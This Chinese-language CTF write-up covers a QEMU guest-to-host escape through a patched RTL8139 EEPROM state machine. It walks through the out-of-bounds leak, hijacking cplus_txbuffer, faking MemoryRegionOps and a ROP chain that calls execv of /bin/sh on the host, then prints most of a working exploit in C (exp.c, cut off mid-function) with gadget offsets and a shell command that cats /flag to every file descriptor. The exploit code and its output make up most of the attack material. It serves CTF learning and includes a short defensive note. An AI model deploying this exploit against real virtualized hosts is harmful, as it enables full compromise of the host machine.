# 01  qemu_escape（PWN 924.65）

赛事：CCB 2026-12-27 · 线上赛
flag：flag{keA1g4TEOtjgLhNoWXITnLgQrqk2LylX}
脚本：`exp.c`
方式：在线（TLS 串口连 guest，guest 内上传并运行 freestanding ELF）
环境：WSL Ubuntu-24.04 + gcc 13.3.0；串口驱动只用 Python 3 标准库 ssl/socket。静态分析用 QEMU 11.1.1 上游源码、GCC 13.3.0 重编 object、Capstone 归一化指令 diff 与 DWARF ptype

> 一句话：RTL8139 的 93C46 EEPROM 补丁让读/写后地址自增且不再掩码 0x3f，guest 可连续越界读写 RTL8139State 尾部；借 cplus_txbuffer 当宿主写指针，一次 C+ TX 同时覆写 bar_io.ops 与 opaque，栈迁移 ROP 调 execv 在宿主读出 /flag。

题面。附件给 qemu-system-x86_64（29,574,832 字节，QEMU 11.1.1，PIE stripped）、libc.so.6、ld-linux-x86-64.so.2、pc-bios、alpine-virt.iso 与 run.sh，run.sh 用 -device rtl8139,mac=52:54:00:12:34:56 启动。在线入口是 QEMU 的 TLS 串口，root 空密码登录 guest，目标是在宿主容器读 /flag。

考点。QEMU 设备模拟漏洞，RTL8139 93C46 EEPROM 状态机的自增地址未掩码导致 16-bit OOB 读/写，再借 PCI Bus Master DMA、cplus_txbuffer 指针与 MemoryRegionOps 函数指针完成 guest 到宿主逃逸。本质是设备模型把同一 C 结构体里的宿主指针暴露给了 guest 可控的越界索引。

思路。第一反应是按 QEMU 默认网卡去读 PCI 00:03.0，结果 vendor_dev=0x100e8086 是 e1000，EEPROM 全 0xffff，真正的 rtl8139 在 00:04.0。确认附件是 QEMU 11.1.1 stripped PIE 后，取上游 v11.1.1 的 rtl8139.c 同编译器重编，函数大小只有 rtl8139_io_writeb 从 0xdd1 变 0xdf4，归一化 diff 的 7 个 hunk 全落在内联的 prom9346 状态机。三处补丁分别启用 Chip9346_data_write、让 data_read 与 data_write 在 16 bit 后执行 ++address 且保持当前模式，而 address 是 uint8_t、只有命令起始值被 &0x3f，于是 contents[64..255] 越界到 RTL8139State+0x2bf8..+0x2d76。窗口里同时有 eeprom 状态机自身、cplus_txbuffer/len/offset、timer 与 bar_io.ops/opaque。OOB 读一次 dump 256 个 word 就能拿 PIE、state 与 txbuf；OOB 写要沿路修复被踩的状态机字段，而且直接改 ops 会被下一次 I/O 立刻触发，所以先改更靠前的 cplus_txbuffer 当任意宿主写指针，再由 C+ TX 的 16 字节 DMA 一次覆盖 ops 与 opaque。

反转：以为要在 guest 里提权或找 QEMU 的现成 CVE，实际串口直接给 root，题目只改了 hw/net/rtl8139.c 的 93C46 状态机，EXP 自带完整利用。更反直觉的是不能按地址升序硬写 bar_io.ops 再写 opaque，写完 ops 后下一个端口 I/O 就会拿着仍是 state 的 opaque 调 fake write 而崩溃。真正的捷径是先把 cplus_txbuffer 改成 &bar_io.ops，让 QEMU 自己的 pci_dma_read 用一次 16 字节 DMA 把 ops 与 opaque 一起写成 fake ops 指针和 ROP 栈指针。

检索链：只读本地附件与解题产物，未搜网络题解。qemu-b 从 GitHub raw 取 QEMU v11.1.1 的 hw/net/rtl8139.c（sha256 06d7d34c2fbb30f9dd9f4304d3a626416f8b2d2a4bb948317b3907925712f0a6），用同版本 GCC 13.3.0 重编 object。上游对目标的 agents/qemu-b/out/diff_io_writeb.txt 给出 7 个 hunk，打三处补丁后的 out/diff_patched.txt 是 784/784 条指令、ratio=1.0000。结构偏移来自 qemu-b/out/ptype.txt 的 DWARF ptype，EEPROM 时序与 C+ TX 描述符取自 qemu-a/exp.c 和 qemu-a/out/remote.log。

关键步骤。读附件指纹得 qemu-system-x86_64 29,574,832 字节、QEMU 11.1.1、GCC 13.3.0、PIE stripped，sha256=59dbb3d45913b66d2a4803758b68dfe7ca36f89541c0a5d977c6a6b612a06186 → qemu-b 用上游 v11.1.1 + GCC 13.3.0 重编并做归一化指令 diff，三处补丁打在 hw/net/rtl8139.c 的 prom9346_decode_command 与 prom9346_shift_clock，打完后与目标 784/784 条指令 ratio=1.0000 → guest 内 iopl(3)，扫 PCI bus0 得 10ec:8139 在 00:04.0，BAR0=0xc001，I/O base=0xc000 → PCI config 0x04 读 0x103 写 0x107 打开 Bus Master，否则 pci_dma_read 全读 0 → 对 Cfg9346(0x50) 做 93C46 bit-bang，READ 0x80|0 连续读 256 个 16-bit word，拿到 ops=pie+0x1a7b640、owner=opaque=state=0x55a9c2aac090、timer 等宿主指针 → 打开 ChipCmd(0x37)=0x04 与 CpCmd(0xE0)=0x0001，mmap 一页并由 /proc/self/pagemap 得 guest 物理页 g_pa，写 TxAddr0/1(0x20/0x24)=ring 物理地址，发 OWN|FS len=0x40 的 non-LS 描述符，让 rtl8139_cplus_transmit_one g_malloc(0x10000) 出 cplus_txbuffer 并 DMA 0x40 字节 → 再 dump EEPROM 读回 txbuf=0x7f4e7cc5e7b0、tlen=65536、toff=64 → 在 guest 页 +0x100 构造 fake MemoryRegionOps：read=pie+0x575c80，write=pie+0x64ce2c（push rdi; pop rsp; ...; ret），endianness=2，impl.min_access_size=1，impl.max_access_size=4，并放 /bin/sh、-c、命令串、argv 与 ROP（pop rdi;ret=pie+0x44d2fd，pop rsi;ret=pie+0x47f1ce，execv@plt=pie+0x34cc80） → 发 OWN|FS len=0x240 的 TX 把整块 payload 写到 txbuf+0 → 发 WRITE 0x40|0，顺序写 word 0..123：word64=4、word68=0x0044、word71=0x0101 维持状态机，word74..115 回放原 timer/tally 值，word116..119=state+0x2cd0（&bar_io.ops），word120=0、word121=1 设 len=0x10000，word122..123=0 设 offset=0 → 在 guest 页 +0x800 放 [txbuf, txbuf+0x200]，发 OWN|FS len=16 的 TX，当前 cplus_txbuffer 已是 &bar_io.ops，pci_dma_read 把 16 字节直接写进 bar_io.ops 与 bar_io.opaque → outl(iob,0) 触发 fake ops.write(pivot)，rsp 跳到 txbuf+0x200 执行 ROP：pop rdi=/bin/sh，pop rsi=argv(["/bin/sh","-c",cmd])，execv@plt，宿主 QEMU 进程被替换成 /bin/sh -c，继承串口 stdio，打印 PWNED_BY_QEMU、uid=0(root)、flag 四次、FLAG_END。

障碍链：

- 第一道障碍是设备认错：第一版 poc1 按 QEMU 默认网卡打 00:03.0，vendor_dev=0x100e8086，EEPROM 全 0xffff → 那是默认 e1000，不是题目 -device rtl8139 → 绕法是扫 bus0 dev0..31 按 vendor 0x10ec、device 0x8139 匹配，实测 dev=4、BAR0=0xc001。
- 第二道障碍是 DMA 描述符的 OWN 位读不到、txbuf 一直为 0 → PCI Bus Master Enable 没开，bus_master_as 的 bus_master_enable_region 处于 disabled，pci_dma_read 全返回 0 → 绕法是 PCI config 0x04 读 0x103 后写 0x107（IO|MEM|BME），再用 TxAddr0/1 指向 guest 页物理地址。
- 第三道障碍是 EEPROM 写流过不了 word64 → 越界窗口 word64..73 正是 eeprom.mode/tick/address/input/output/eecs/eesk 自身，写错就把 data_write 状态机打断 → 绕法是 word64=4、word68=0x0044、word71=0x0101，word66/67/69 等按 handler 行为清零，word74..115 回放旧值。
- 第四道障碍是 bar_io.ops 在内存里位于 bar_io.opaque 之前 → 直接用 EEPROM 顺序写会先把 ops 改成 fake，下一次端口 I/O 就以仍是 state 的 opaque 调 fake write 并崩溃 → 绕法是先写更靠前的 cplus_txbuffer 指针指向 &bar_io.ops，再用一次 16 字节 C+ TX DMA 同时写入 [fake_ops_ptr, rop_ptr] 与随即可用的 opaque。
- 第五道障碍是远程串口会提前断线 → remote_exp.py 原来用 ssl.SSLSocket.recv(1, MSG_PEEK) 在非阻塞 socket 上探活，SSLWantReadError 被当成断开 → 绕法是删掉 MSG_PEEK，以 recv 返回 b'' 判 EOF，重连后一轮跑通。

结论。附件 qemu-system-x86_64 sha256=59dbb3d45913b66d2a4803758b68dfe7ca36f89541c0a5d977c6a6b612a06186，QEMU 11.1.1，rtl8139_io_writeb 目标偏移 0x576870、大小 0xdf4，上游重编为 0xdd1，打三处补丁后归一化 diff 为 784/784 条指令、ratio=1.0000。远程 remote.log：rtl dev=4 bar0=0x0000c001，pcicmd 0x00000103 -> 0x00000107，ops=0x55a99e8c0640 且 pie=0x55a99ce45000（差 0x1a7b640），owner=opaque0=0x55a9c2aac090，txbuf=0x7f4e7cc5e7b0，tlen=65536、toff=64；TRIGGER 后 PWNED_BY_QEMU、uid=0(root) gid=0(root) groups=0(root)、flag{keA1g4TEOtjgLhNoWXITnLgQrqk2LylX} 连续 4 次、FLAG_END。qemu-b 本地 timer 路线交叉验证：GOT[read]=0x7dfcf32c8ce0，libc_base=0x7dfcf31ad000，system=0x7dfcf3205750，读 libc base 前 4 字节得 0x464c457f，宿主输出 HOST_PWNED。平台回执 is_pass:true、score:924.65、is_duplicate:false。

关键输出：

```text
[1] rtl dev=4 bar0=0x0000c001
[2] pcicmd 0x00000103 -> 0x00000107
[3] ops=000055a99e8c0640
[4] owner=000055a9c2aac090
[5] txbuf=00007f4e7cc5e7b0
[6] tlen=65536 toff=64
[7] pie=000055a99ce45000
[8] TRIGGER
[9] PWNED_BY_QEMU
[10] uid=0(root) gid=0(root) groups=0(root)
[11] flag{keA1g4TEOtjgLhNoWXITnLgQrqk2LylX}
[12] flag{keA1g4TEOtjgLhNoWXITnLgQrqk2LylX}
[13] flag{keA1g4TEOtjgLhNoWXITnLgQrqk2LylX}
[14] flag{keA1g4TEOtjgLhNoWXITnLgQrqk2LylX}
[15] FLAG_END
[16] 附件 sha256 59dbb3d45913b66d2a4803758b68dfe7ca36f89541c0a5d977c6a6b612a06186，rtl8139_io_writeb 目标 0x576870 size 0xdf4，上游重编 0xdd1，打补丁后 784/784 条指令 ratio=1.0000
[17] qemu-b 本地 timer 路线 GOT[read]=0x7dfcf32c8ce0 libc_base=0x7dfcf31ad000 system=0x7dfcf3205750 *(u32*)libc_base=0x464c457f HOST_PWNED
[18] 平台回执 is_pass:true、score:924.65、is_duplicate:false
```

踩过的坑：

| 现象 | 原因 | 改法 |
|---|---|---|
| qemu-b 第一版 poc1 读 EEPROM 全 0xffff，PCI vendor_dev=0x100e8086 | 打到 QEMU 默认 e1000（00:03.0），rtl8139 实际在 00:04.0 | 扫描 bus0 按 10ec:8139 匹配并打印 BAR0 确认 c001 |
| EEPROM OOB 读成功但 C+ TX 后 txbuf 仍为 0，desc0 停在带 OWN 与 FS 的 0xa0000040 没有写回 | PCI Bus Master 没开，bus_master_as disabled 导致 pci_dma_read 读到全 0 | PCI config 0x04 读 0x103 后写 0x107 |
| EEPROM 写流一过 word64 后续 word 不再生效 | 越界窗口 word64..73 就是 eeprom.mode/tick/address/input/output/eecs/eesk 自身 | word64=4、word68=0x0044、word71=0x0101，其余按 handler 行为与旧值回放 |
| 想直接 EEPROM 写 bar_io.ops 会立刻崩 | ops 在 word172..175 先于 opaque 176..179，写完 ops 后下一次端口 I/O 就用仍是 state 的 opaque 调 fake ops | 只改 cplus_txbuffer，再用一次 16 字节 C+ TX DMA 同时覆盖 ops 与 opaque |
| 第一次远程连接只输出到 EXP_BEGIN 附近就中断 | remote_exp.py 在非阻塞 SSL socket 上 recv(1, MSG_PEEK) 探活抛 SSLWantReadError，被 r_alive 当成断开 | 去掉 MSG_PEEK，用 recv 返回 b'' 判 EOF，重连后成功 |
| 担心宿主 /flag 只回显到串口 stdout，换部署可能丢输出 | 不同部署的 chardev 拓扑不保证 stdout 就是唯一通道 | 命令加 for f in /proc/self/fd/* 多 fd 兜底，远程实测 flag 打印 4 次，fd/3 不可写有一条报错不影响出旗 |
| qemu-b 的 timer 路线用 memcpy@GOT 算 libc base 偏了 | memcpy 是 IFUNC，GOT 指向 CPU 选的 __memcpy_avx_* 实现而非名义符号 | 改用非 IFUNC 的 read@GOT(0x1b20ff8)+0x11bce0，并在 libc base 读回 ELF magic 0x464c457f |
| TimerInt 写完后要等约 129 秒才回调 | TCTR_base 太旧且 delta 超界时 rtl8139_set_next_tctr_time 会加一个 2^32*30ns≈128.8s 周期 | 先 outl(BAR+0x48,0) 刷新 TCTR_base 再写 FlashReg 0x100000，约 31.5ms 触发 |

原理回溯。根因是挑战补丁在 prom9346_decode_command 把 Chip9346_op_write 的 mode 由 Chip9346_none 改成 Chip9346_data_write，又在 prom9346_shift_clock 的 data_read/data_write tick==16 分支加入 ++eeprom->address 并保持当前模式，却只在命令解码时对起始地址做 & EEPROM_9346_ADDR_MASK(0x3f)。address 是 uint8_t，自增可到 255，contents[64] 只有 64 项，于是每次 16-bit 读/写落到 state+0x2b78+2*address，覆盖 state+0x2bf8..+0x2d76。触发条件是 guest root 用 iopl(3) 拿端口 I/O，定位 10ec:8139（00:04.0，BAR0 0xc001），对 BAR0+0x50 的 Cfg9346 做 93C46 bit-bang，READ 用 0x80|addr，WRITE 用 0x40|addr，起始 addr 0..63 后自动递增即可越界。利用原理是先用 OOB 读泄漏 PIE/state/txbuf，再把 cplus_txbuffer 改成 &bar_io.ops，用 PCI C+ TX 的 pci_dma_read 写 16 字节 fake ops 与 opaque，最后端口 I/O 调 fake ops.write 的 push rdi; pop rsp gadget 迁移到堆上 ROP 调 execv。qemu-b 还给出第二条终点：任意读 GOT 得 libc base，覆写 QEMUTimer.cb=system、opaque=命令串，写 TimerInt 触发定时器。防御视角是自增后必须 &0x3f 或对 contents 索引做边界检查，EEPROM 状态字段不应与 contents 相邻且可被越界写，设备模型不应把 guest 可控 DMA 写进未校验的宿主指针，QEMU 进程应用 seccomp 禁 execve 且不要把 flag 放在同一可执行容器里。

锚点：RTL8139 是真实存在的 Realtek 网卡，QEMU 的 hw/net/rtl8139.c 模拟其 93C46 EEPROM。QEMU 设备模型 guest-to-host 逃逸是现实攻击面，现实案例有 Venom（CVE-2015-3456，QEMU FDC 设备模拟越界）。本题没有引用现成 CVE，漏洞来自挑战者给 EEPROM 状态机打的三处补丁。

复盘。卡在设备认错与 Bus Master 未开，第一版读 00:03.0 得到全 0xffff，后来又在 C+ TX 看到 txbuf 一直为 0。转折点有三个：用同编译器重编上游 object 把差异收敛到 rtl8139_io_writeb 的 7 个 hunk，意识到 word64..73 是状态机自身并手工回放，发现 ops 在 opaque 之前不能直接写而改用 cplus_txbuffer 加一次 16 字节 DMA。查了 QEMU 11.1.1 上游 hw/net/rtl8139.c、gdb ptype 的 DWARF 布局与 RTL8139 93C46 时序，未看网络题解。沉淀：QEMU pwn 先比上游，看函数大小与归一化指令 diff 找定制补丁，再看设备状态结构体邻接字段能否把越界索引变成宿主任意读写，设备模型里 guest 可见的 DMA 地址字段是最高价值目标。压槽五槽：目标物=宿主容器 /flag；入口分工=TLS 串口是 guest root 控制台，rtl8139 设备模型（PCI 00:04.0，BAR0 0xc001）是宿主攻击面，附件 qemu 二进制是白盒；身份=guest root 经设备模拟进入宿主 QEMU 进程，最终宿主容器 root；判据来源=附件 sha256 对应 QEMU 11.1.1，三处补丁重编后 784/784 指令 ratio=1.0000 与 DWARF ptype 偏移，最终看宿主 uid=0(root) 与 flag；否定式说明=上游 93C46 写路径是死代码（mode 回到 Chip9346_none）→ 反向读：补丁把写模式启用了，EEPROM 写就是第二把原语，而「不能直接写 ops」→ 反向读：必须借 cplus_txbuffer 让 DMA 一次覆盖 ops 与 opaque。

![图 01-1  qemu_escape 出旗页](images/01-1-出旗页.png)

## 关键脚本

### `exp.c`

```c
// RTL8139 EEPROM OOB -> cplus_txbuffer arbitrary host write -> fake MemoryRegionOps -> stack pivot -> ROP execv
// Freestanding x86_64 guest payload.
typedef unsigned char u8; typedef unsigned short u16; typedef unsigned int u32; typedef unsigned long u64; typedef long i64;

static inline i64 sc(i64 n, i64 a, i64 b, i64 c, i64 d, i64 e, i64 f) {
    register i64 rax __asm__("rax") = n, rdi __asm__("rdi") = a, rsi __asm__("rsi") = b,
                 rdx __asm__("rdx") = c, r10 __asm__("r10") = d, r8 __asm__("r8") = e, r9 __asm__("r9") = f;
    __asm__ volatile("syscall" : "+a"(rax) : "D"(rdi), "S"(rsi), "d"(rdx), "r"(r10), "r"(r8), "r"(r9) : "rcx", "r11", "memory");
    return rax;
}
static void wr(const char *s, u64 n) { sc(1, 1, (i64)s, n, 0, 0, 0); }
static u64 slen(const char *s) { u64 n = 0; while (s[n]) n++; return n; }
static void puts_(const char *s) { wr(s, slen(s)); }
static void puthex(u64 v, int digits) {
    char b[24]; b[0] = '0'; b[1] = 'x';
    for (int i = 0; i < digits; i++) { int sh = (digits - 1 - i) * 4; int d = (v >> sh) & 0xf; b[2 + i] = d < 10 ? '0' + d : 'a' + d - 10; }
    b[2 + digits] = 0; wr(b, 2 + digits);
}
static void putdec(u64 v) { char b[24]; int i = 23; b[i] = 0; if (!v) b[--i] = '0'; while (v) { b[--i] = '0' + (v % 10); v /= 10; } wr(&b[i], 23 - i); }
static void put64(u64 v) { for (int i = 15; i >= 0; i--) { int d = (v >> (i * 4)) & 0xf; char c = d < 10 ? '0' + d : 'a' + d - 10; wr(&c, 1); } }
static void memzero(void *p, u64 n) { u8 *q = (u8 *)p; for (u64 i = 0; i < n; i++) q[i] = 0; }
static void memcpy_(void *d, const void *s, u64 n) { u8 *a = (u8 *)d; const u8 *b = (const u8 *)s; for (u64 i = 0; i < n; i++) a[i] = b[i]; }
void *memset(void *d, int c, u64 n) { u8 *a = (u8 *)d; for (u64 i = 0; i < n; i++) a[i] = (u8)c; return d; }
void *memcpy(void *d, const void *s, u64 n) { memcpy_(d, s, n); return d; }

static inline void outb(u16 p, u8 v) { __asm__ volatile("outb %0, %1" :: "a"(v), "Nd"(p)); }
static inline u8 inb(u16 p) { u8 v; __asm__ volatile("inb %1, %0" : "=a"(v) : "Nd"(p)); return v; }
static inline void outw(u16 p, u16 v) { __asm__ volatile("outw %0, %1" :: "a"(v), "Nd"(p)); }
static inline u16 inw(u16 p) { u16 v; __asm__ volatile("inw %1, %0" : "=a"(v) : "Nd"(p)); return v; }
static inline void outl(u16 p, u32 v) { __asm__ volatile("outl %0, %1" :: "a"(v), "Nd"(p)); }
static inline u32 inl(u16 p) { u32 v; __asm__ volatile("inl %1, %0" : "=a"(v) : "Nd"(p)); return v; }

static u32 pci_read32(u8 bus, u8 dev, u8 fn, u8 off) {
    outl(0xcf8, 0x80000000u | ((u32)bus << 16) | ((u32)dev << 11) | ((u32)fn << 8) | (off & 0xfc));
    return inl(0xcfc);
}
static void pci_write32(u8 bus, u8 dev, u8 fn, u8 off, u32 val) {
    outl(0xcf8, 0x80000000u | ((u32)bus << 16) | ((u32)dev << 11) | ((u32)fn << 8) | (off & 0xfc));
    outl(0xcfc, val);
}

#define REG_CFG9346 0x50
static u16 iob;
static void ee_wire(int cs, int sk, int di) { outb(iob + REG_CFG9346, (u8)(0x80 | (cs << 3) | (sk << 2) | (di << 1))); }
static int ee_clock(int di) { ee_wire(1, 0, di); ee_wire(1, 1, di); return inb(iob + REG_CFG9346) & 1; }
static void ee_begin(void) { ee_wire(0, 0, 0); ee_wire(1, 0, 0); }
static void ee_end(void) { ee_wire(0, 0, 0); outb(iob + REG_CFG9346, 0x00); }
static void ee_send_bits(u32 v, int n) { for (int i = n - 1; i >= 0; i--) ee_clock((v >> i) & 1); }
// Read 256 words starting at address 0 (uses patched auto-increment -> OOB words 64..255)
static void ee_read_all(u16 *words) {
    ee_begin();
    ee_clock(1);              // sync
    ee_send_bits(0x80 | 0, 8); // READ command, addr 0
    for (int i = 0; i < 256; i++) {
        u16 w = 0;
        for (int b = 0; b < 16; b++) w = (u16)((w << 1) | ee_clock(0));
        words[i] = w;
    }
    ee_end();
}
// Write n words starting at address 0, auto-incrementing (patched -> OOB words 64..)
static void ee_write_n(const u16 *words, int n) {
    u16 dummy[256]; (void)dummy;
    ee_begin();
    ee_clock(1);
    ee_send_bits(0x40 | 0, 8); // WRITE command, addr 0
    for (int i = 0; i < n; i++) {
        u16 v = words[i];
        for (int b = 15; b >= 0; b--) ee_clock((v >> b) & 1);
    }
    ee_end();
}

// guest page used for PCI DMA structures
static u8 *g_pg;
static u64 g_pa;
static u64 virt_to_phys(void *p) {
    i64 fd = sc(2, (i64)"/proc/self/pagemap", 0, 0, 0, 0, 0);
    if (fd < 0) { puts_("open pagemap fail\n"); return 0; }
    u64 va = (u64)p;
    u64 entry = 0;
    i64 r = sc(17, fd, (i64)&entry, 8, (i64)((va >> 12) * 8), 0, 0);
    sc(3, fd, 0, 0, 0, 0, 0);
    if (r != 8) { puts_("pread pagemap fail\n"); return 0; }
    puts_("pagemap entry="); put64(entry); puts_("\n");
    if (!(entry & (1ULL << 63))) { puts_("page not present\n"); return 0; }
    u64 pfn = entry & ((1ULL << 55) - 1);
    return (pfn << 12) | (va & 0xfff);
}

#define CP_TX_OWN (1u<<31)
#define CP_TX_EOR (1u<<30)
#define CP_TX_FS  (1u<<29)
#define CP_TX_LS  (1u<<28)

static void tx_ring_send(u32 dw0, u64 bufpa, u32 len) {
    u32 *d = (u32 *)g_pg; // descriptor 0 at page offset 0, descriptor 1 at offset 16
    d[0] = dw0 | (len & 0xffff);
    d[1] = 0;
    d[2] = (u32)bufpa;
    d[3] = (u32)(bufpa >> 32);
    for (int i = 4; i < 8; i++) d[i] = 0; // descriptor 1: host-owned -> loop stops
    outb(iob + 0x37, 0x04);           // ChipCmd = CmdTxEnb (resets currCPlusTxDesc=0)
    outl(iob + 0x20, (u32)g_pa);      // TxAddr[0] = ring phys low
    outl(iob + 0x24, (u32)(g_pa >> 32)); // TxAddr[1] = ring phys high
    outb(iob + 0xD9, 0x40);           // TxPoll: start C+ transmit
}

static u64 read_u64_words(const u16 *w, int idx) {
    u64 v = 0;
    for (int i = 0; i < 4; i++) v |= ((u64)w[idx + i]) << (16 * i);
    return v;
}

void _start(void) {
    puts_("\nEXP_BEGIN\n");
    long r = sc(172, 3, 0, 0, 0, 0, 0); // iopl(3)
    puts_("iopl="); putdec((u64)r); puts_("\n");

    // locate rtl8139 10ec:8139 on bus 0
    int dev_found = -1; u32 bar = 0;
    for (int dev = 0; dev < 32; dev++) {
        u32 vd = pci_read32(0, (u8)dev, 0, 0x00);
        if ((vd & 0xffff) == 0x10ec && ((vd >> 16) & 0xffff) == 0x8139) {
            dev_found = dev; bar = pci_read32(0, (u8)dev, 0, 0x10); break;
        }
    }
    puts_("rtl dev="); putdec((u64)dev_found); puts_(" bar0="); puthex(bar, 8); puts_("\n");
    if (dev_found < 0 || !(bar & 1)) { puts_("no rtl8139 io bar\n"); sc(60, 1, 0, 0, 0, 0, 0); for(;;){} }
    iob = (u16)(bar & 0xfffc);
    // enable PCI I/O + Memory + Bus Master (bus_master_enable_region is disabled until BME set)
    u32 pcmd = pci_read32(0, (u8)dev_found, 0, 0x04);
    pci_write32(0, (u8)dev_found, 0, 0x04, pcmd | 0x7);
    puts_("pcicmd "); puthex(pcmd, 8); puts_(" -> "); puthex(pci_read32(0, (u8)dev_found, 0, 0x04), 8); puts_("\n");

    u8 mac[6]; for (int i = 0; i < 6; i++) mac[i] = inb(iob + i);
    puts_("mac="); for (int i = 0; i < 6; i++) { puthex(mac[i], 2); puts_(i < 5 ? ":" : "\n"); }

    // map one guest page and resolve its guest physical address
    g_pg = (u8 *)sc(9, 0, 0x1000, 3, 0x22, (i64)-1, 0);
    if ((i64)g_pg < 0) { puts_("mmap fail\n"); sc(60, 1, 0, 0, 0, 0, 0); for(;;){} }
    memzero(g_pg, 0x1000);
    g_pa = virt_to_phys(g_pg);
    puts_("pg_va="); puthex((u64)g_pg, 16); puts_(" pg_pa="); puthex(g_pa, 16); puts_("\n");
    if (!g_pa) { puts_("pa fail\n"); sc(60, 1, 0, 0, 0, 0, 0); for(;;){} }

    // ---- EEPROM dump #0 (before allocation) ----
    u16 w0[256]; ee_read_all(w0);
    puts_("w0[0..7]="); for (int i = 0; i < 8; i++) { puthex(w0[i], 4); puts_(" "); } puts_("\n");
    puts_("w0 ops(172..175)="); for (int i = 172; i < 176; i++) { puthex(w0[i], 4); puts_(" "); } puts_("\n");
    puts_("w0 owner(164..167)="); for (int i = 164; i < 168; i++) { puthex(w0[i], 4); puts_(" "); } puts_("\n");
    puts_("w0 opaque(176..179)="); for (int i = 176; i < 180; i++) { puthex(w0[i], 4); puts_(" "); } puts_("\n");
    puts_("w0 txbuf(116..119)="); for (int i = 116; i < 120; i++) { puthex(w0[i], 4); puts_(" "); } puts_("\n");

    // ---- enable C+ TX, allocate cplus_txbuffer via first transmit descriptor ----
    outb(iob + 0x37, 0x04);   // ChipCmd: TxEnb
    outw(iob + 0xE0, 0x0001); // CpCmd: CPlusTxEnb
    memzero(g_pg + 0x100, 0x100);
    for (int i = 0; i < 0x40; i++) g_pg[0x100 + i] = (u8)(0x41 + (i & 15));
    tx_ring_send(CP_TX_OWN | CP_TX_FS, g_pa + 0x100, 0x40);
    puts_("alloc tx done; cpcmd="); puthex(inw(iob + 0xE0), 4);
    puts_(" chipcmd="); puthex(inb(iob + 0x37), 2);
    puts_(" txaddr0="); puthex(inl(iob + 0x20), 8);
    puts_(" txaddr1="); puthex(inl(iob + 0x24), 8);
    puts_(" desc0="); puthex(((u32 *)g_pg)[0], 8);
    puts_("\n");

    // ---- EEPROM dump #1: live pointers ----
    u16 w1[256]; ee_read_all(w1);
    u64 ops = read_u64_words(w1, 172);
    u64 owner = read_u64_words(w1, 164);
    u64 opaque0 = read_u64_words(w1, 176);
    u64 txbuf = read_u64_words(w1, 116);
    u64 tlen = (u64)(u32)((u32)w1[120] | ((u32)w1[121] << 16));
    u64 toff = (u64)(u32)((u32)w1[122] | ((u32)w1[123] << 16));
    u64 namep = read_u64_words(w1, 248);
    puts_("ops="); put64(ops); puts_("\nowner="); put64(owner); puts_("\nopaque0="); put64(opaque0); puts_("\ntxbuf="); put64(txbuf); puts_("\n");
    puts_("tlen="); putdec(tlen); puts_(" toff="); putdec(toff); puts_("\nname="); put64(namep); puts_("\n");

    const u64 OFF_RTL_OPS = 0x1a7b640;
    const u64 OFF_READ = 0x575c80;
    const u64 OFF_PIVOT = 0x64ce2c;
    const u64 OFF_POP_RDI = 0x44d2fd;
    const u64 OFF_POP_RSI = 0x47f1ce;
    const u64 OFF_EXECV_PLT = 0x34cc80;
    if ((ops & 0xfff) != 0x640) { puts_("bad ops leak\n"); }
    u64 pie = ops - OFF_RTL_OPS;
    puts_("pie="); put64(pie); puts_("\n");
    u64 state = owner;
    if (opaque0 != state) puts_("warn owner!=opaque0\n");
    if (!txbuf) { puts_("txbuf null\n"); sc(60, 1, 0, 0, 0, 0, 0); for(;;){} }

    // ---- build payload at g_pg+0x100: fake MemoryRegionOps + strings + argv + ROP ----
    u8 *pay = g_pg + 0x100;
    memzero(pay, 0x400);
    u64 *q = (u64 *)pay;
    q[0] = pie + OFF_READ;      // ops.read (unused)
    q[1] = pie + OFF_PIVOT;     // ops.write -> pivot gadget
    q[2] = 0; q[3] = 0;
    *(u32 *)(pay + 32) = 2;     // DEVICE_LITTLE_ENDIAN
    *(u32 *)(pay + 64) = 1;     // impl.min_access_size
    *(u32 *)(pay + 68) = 4;     // impl.max_access_size

    const char *s_path = "/bin/sh";
    const char *s_argc = "-c";
    const char *s_cmd = "echo PWNED_BY_QEMU; id; cat /flag 2>&1; for f in /proc/self/fd/*; do cat /flag >$f 2>/dev/null; done; echo FLAG_END";
    u64 path_ptr = txbuf + 0x60;
    u64 argc_ptr = txbuf + 0x70;
    u64 cmd_ptr = txbuf + 0x80;
    memcpy_(pay + 0x60, s_path, slen(s_path) + 1);
    memcpy_(pay + 0x70, s_argc, slen(s_argc) + 1);
    memcpy_(pay + 0x80, s_cmd, slen(s_cmd) + 1);
    u64 *argv = (u64 *)(pay + 0x180);
    argv[0] = path_ptr; argv[1] = argc_ptr; argv[2] = cmd_ptr; argv[3] = 0;

    u64 rop_ptr = txbuf + 0x200;
    u64 *rop = (u64 *)(pay + 0x200);
    rop[0] = pie + OFF_POP_RDI;
    rop[1] = path_ptr;
    rop[2] = pie + OFF_POP_RSI;
    rop[3] = txbuf + 0x180;
    rop[4] = pie + OFF_EXECV_PLT;
    rop[5] = 0;

    // stage payload into cplus_txbuffer offset 0 (FS resets offset)
    tx_ring_send(CP_TX_OWN | CP_TX_FS, g_pa + 0x100, 0x240);
    puts_("stage payload done\n");

    // ---- EEPROM write stream: set cplus_txbuffer = state+0x2cd0 (&bar_io.ops), len=0x10000, offset=0 ----
    u16 ww[124];
    for (int i = 0; i < 124; i++) ww[i] = w1[i];
    // EEPROM state-machine fields live in OOB words 64..73; keep state alive through the stream:
    ww[64] = 4;      // mode low16 = Chip9346_data_write
    ww[65] = 0;      // mode high16
    ww[66] = 0;      // tick low16
    ww[67] = 0;      // tick high16
    ww[68] = 0x0044; // address byte = 68, then ++ -> 69
    ww[69] = 0;      // input (self)
    ww[70] = 0;      // output
    ww[71] = 0x0101; // eecs=1, eesk=1, eedi=0, eedo=0
    ww[72] = 0;      // eedi/eedo/pad
    ww[73] = 0;      // pad
    u64 troot = state + 0x2cd0; // &s->bar_io.ops
    ww[116] = (u16)(troot & 0xffff);
    ww[117] = (u16)((troot >> 16) & 0xffff);
    ww[118] = (u16)((troot >> 32) & 0xffff);
    ww[119] = (u16)((troot >> 48) & 0xffff);
    ww[120] = 0; ww[121] = 1; // len = 0x10000
    ww[122] = 0; ww[123] = 0; // offset = 0
    puts_("eeprom write stream...\n");
    ee_write_n(ww, 124);
    puts_("eeprom write done\n");

    // ---- final TX: pci_dma_read writes [fake_ops, rop] to &bar_io.ops / &bar_io.opaque ----
    u64 *w16 = (u64 *)(g_pg + 0x800);
    w16[0] = txbuf;       // bar_io.ops
    w16[1] = rop_ptr;     // bar_io.opaque
    puts_("dma overwrite ops/opaque...\n");
    tx_ring_send(CP_TX_OWN | CP_TX_FS, g_pa + 0x800, 16);
    puts_("TRIGGER\n");
    // next port access dispatches through fake ops->write (pivot with rdi=opaque=rop_ptr)
